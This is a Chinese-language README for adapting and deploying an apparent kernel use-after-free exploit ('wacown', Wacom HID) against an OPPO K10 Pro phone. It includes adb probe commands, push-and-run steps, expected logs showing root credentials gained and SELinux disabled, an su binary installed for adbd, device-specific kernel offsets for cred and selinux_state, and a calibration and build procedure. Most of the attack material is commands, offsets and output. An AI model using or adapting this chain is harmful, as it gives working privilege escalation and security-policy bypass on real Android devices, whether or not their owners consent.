# wacown for OPPO K10 Pro 5G (PGIM10) —— CVE-2026-99491 / Wacom-HID UAF

上游：`R0rt1z2/CVE-2026-99491`（"wacown"，fixed at `1aa404f1`）。
本目录提供：本机内核 `5.4.233-qgki-22709-g578111018ad8` 的 target profile、生成脚本、
带「标定模式」的构建脚本，以及 CI（`.github/workflows/wacown-build.yml`）。

产物：`wacown`（静态 aarch64，~456 KB）+ `pgim10.h` + `wacown.sha256`
→ GitHub Actions artifact `wacown-pgim10-<run_id>`。

> 结论先说：**这不是首选方案**。见 `../upstream-feasibility.md`——首选仍然是已经构建好的
> GhostLock 5.4 payload。wacown 只在本机能过下面 3 道门时才值得折腾，而 3 道门都还是未知数。

---

## 0. 先做 3 条 5 秒检查（不过就别往下看了）

```bash
# ① shell 能不能打开 /dev/uhid（决定生死）
adb shell 'ls -lZ /dev/uhid; head -c 0 /dev/uhid; echo uhid_rc=$?'

# ② perf 是否被挡（被挡时工具会退到 simpleperf，再退到 kallsyms）
adb shell 'cat /proc/sys/kernel/perf_event_paranoid'
adb shell 'ls -l /system/bin/simpleperf_app_runner'

# ③ kallsyms 是否可读（能读到真地址就能绕开 perf 标定）
adb shell 'head -3 /proc/kallsyms; grep -E " (_text|selinux_state)$" /proc/kallsyms'
```

判定：

| 结果 | 含义 |
| --- | --- |
| ① `uhid_rc=0`（或 `Permission denied` 但 SELinux 是 permissive） | 可以继续 |
| ① `Permission denied` + `u:r:shell:s0` enforcing | **到此为止**，这条链在 ColorOS 上打不通，回用 GhostLock |
| ② paranoid ≤ 2 且没被 SELinux 挡 | perf 泄漏可用，但要先标定下面第 3 节的 2 个偏移 |
| ③ 能看到真地址（`0xffffff80…`） | 走 kallsyms 泄漏，**不需要**标定 perf 偏移，成功率最高的一条路 |
| ②③ 都不行 | 只能在设备上标定 perf 偏移，且不保证成功 |

## 1. 部署

```bash
adb push wacown /data/local/tmp/
adb shell chmod 755 /data/local/tmp/wacown
adb shell /data/local/tmp/wacown -v          # 先看日志
```

成功时会看到（上游日志格式）：

```
[*] main: profile=pgim10-CN01-192 su_path=/data/local/tmp/su
[*] main: target uid=2000 cpus=8
[*] spray: pairs=24 object=1664
[+] main: base=0xffffff80… cred=0xffffff80… kind=0 rounds=0
[+] cred: uid=0 euid=0 fsuid=0 capprm=…
[*] selinux: 1 to 0 context=ok
[+] main: root uid=0 euid=0 su_path=ok daemon ready
```

然后 `adb shell su`（su 会被塞进 adbd 的 PATH），或者 `wacown -c 'id'` 直接跑命令。
重启即失效；想撤销就重启。

失败常见日志与含义：

| 日志 | 含义 / 下一步 |
| --- | --- |
| `no profile for arch=… device=… kernel=…` | `uname -r`/`uname -v` 与 profile 不一致，贴日志给我改 |
| `uhid: open` / `wacom: uhid_open` 相关失败 | 第 0 节①没过 |
| `perf blocked by selinux` → `simpleperf: …` 失败 | 泄漏链走不通，见第 3 节 |
| `main: perf rounds=… samples=0` | perf 起来了但样本没被接受 → 标定 `perf_ret_*` |
| 卡住后重启/黑屏 | 触发阶段异常，**先冷启动**再用标定模式抓日志 |

## 2. 本机 profile 的每个值从哪来

`pgim10.h` 由 `gen_profile.py` 从**本机 Image 的真实 kallsyms 表**（`../payload/out/nm.txt.gz`，
189,384 个符号）生成，可复算、可改：

| 字段 | 值 | 来源 |
| --- | --- | --- |
| `kimage_base_min/max` | `0xffffff8008000000` ~ `+512 MiB` | `_text` 向下对齐 2 MiB；arm64 `KERNEL_IMAGE_SIZE` |
| `direct_map_base/end` | `0xffffff8000000000` / `0xffffffc000000000` | `VA_BITS=39` → `-(1<<39)` / `-(1<<38)`（**不是** 48 位常量） |
| `kaslr_align` / `kaslr_bucket_offset` | `0x200000` / `0x200000` | `commit_creds` 所在 2 MiB 桶 |
| `kernel_text_offset` | `0x80044` | `_text(0xffffff8008080044) - image_base` |
| `selinux_state_off` | `0x2f08fbc` | 实测；`initialized +3`、`enforcing +1`（vanilla 5.4 `struct selinux_state`） |
| `kptr_restrict_off` | `0x2bb85fc` | 实测 |
| `cred_*` | 见文件 | vanilla 5.4 `struct cred`（uid 0x4 / euid 0x14 / fsuid 0x1c / cap 0x30…0x48） |
| `input_dev_*` | `0x28 / 0xC8 / 0x1D0 / 0x5E8 / 0x5EC / 0x5F0` | **5.4 家族常量**，本机无 BTF，无法离线核对 |
| `perf_sample_low/high_setuid` | `[0x136708, 0x1367cc)` | `commit_creds` 的桶内偏移 |
| `perf_sample_low/high_prep` | `[0x1360e8, 0x136358)` | `prepare_creds` 的桶内偏移 |
| `perf_ret_setuid_off` | `0x31e674` | **猜测值** = `__arm64_sys_setuid`（需标定） |
| `perf_ret_wrapper_off` | `0x31e4c0` | **猜测值** = `__sys_setuid`（需标定） |
| `spray_*` / `exploit_max_rounds` | 24 / 1664 / 4096 / 512 / 300ms / 20000 | 5.4 家族默认 |

## 3. 标定那 2 个返回地址偏移（唯一需要上机的部分）

上游只用「调用链里两个**精确**返回地址」来确认样本可信，所以这两个数必须等于本机 `__sys_setuid`
/ `__arm64_sys_setuid` 里 `bl` 之后的返回地址。CI 构建里已经打了一个标定补丁：

```bash
adb shell 'WACOWN_CALIB=1 /data/local/tmp/wacown -v 2>&1 | grep CALIB | head -60'
```

会打出形如：

```
CALIB ip=0x… off=0x3367xx reg=0x… nr=9
CALIB cc[0]=0x… off=0x31exxx
CALIB cc[1]=0x… off=0x3367xx
…
```

把 `off=` 里**稳定重复出现**的两个值分别对应到 wrapper / setuid（setuid 的那个通常紧邻
`perf_sample_low_setuid` 附近），然后用它们重新构建：

```bash
# 本地
NDK=/path/to/ndk ./build_wacown.sh          # 先改 gen_profile.py 的默认值
# 或 CI（workflow_dispatch，可带 override）
python3 gen_profile.py --nm nm.txt.gz --out pgim10.h \
    --perf-ret-setuid-off 0x31exxx --perf-ret-wrapper-off 0x31exxx
```

## 4. 重新构建

```bash
# 本机（需要 NDK）
NDK=$ANDROID_NDK_LATEST_HOME ./build_wacown.sh      # → out/wacown

# 改动 pgim10.h / gen_profile.py 后 push 本目录也会自动触发 CI 构建
```

`build_wacown.sh` 做的事：拉上游 `1aa404f1` → 塞入 `include/profiles/pgim10.h` →
在 `src/profiles.c` 里注册（**排在所有内置机型之前**）→ 给 `src/kaslr/perf.c` 加 `WACOWN_CALIB`
诊断 → `make NDK=…`（`-static -s`，API 30）。

## 5. 风险清单（诚实版）

1. **`/dev/uhid` 权限**：ColorOS 大概率只给 root/system，shell 打不开 → 整条链在第一步就死。
2. **KASLR 泄漏**：perf 若被 SELinux 挡，simpleperf 兜底在用户版系统上基本不存在
   （无 `simpleperf_app_runner`、无可 `run-as` 的包），kallsyms 又被 `kptr_restrict=2` 遮住。
3. **`input_dev_*` 偏移未知**：本机无 BTF，只能沿用 5.4 家族常量；若 `struct input_dev`
   布局不同，触发阶段会写错假设备 → 内核崩/重启（冷启动可恢复，不砖）。
4. **两个 `perf_ret_*` 未标定**：见第 3 节。
5. 该 CVE 的修复（Lee Jones，Wacom HID UAF）已经进上游，OPPO 若回补补丁则整条链失效。
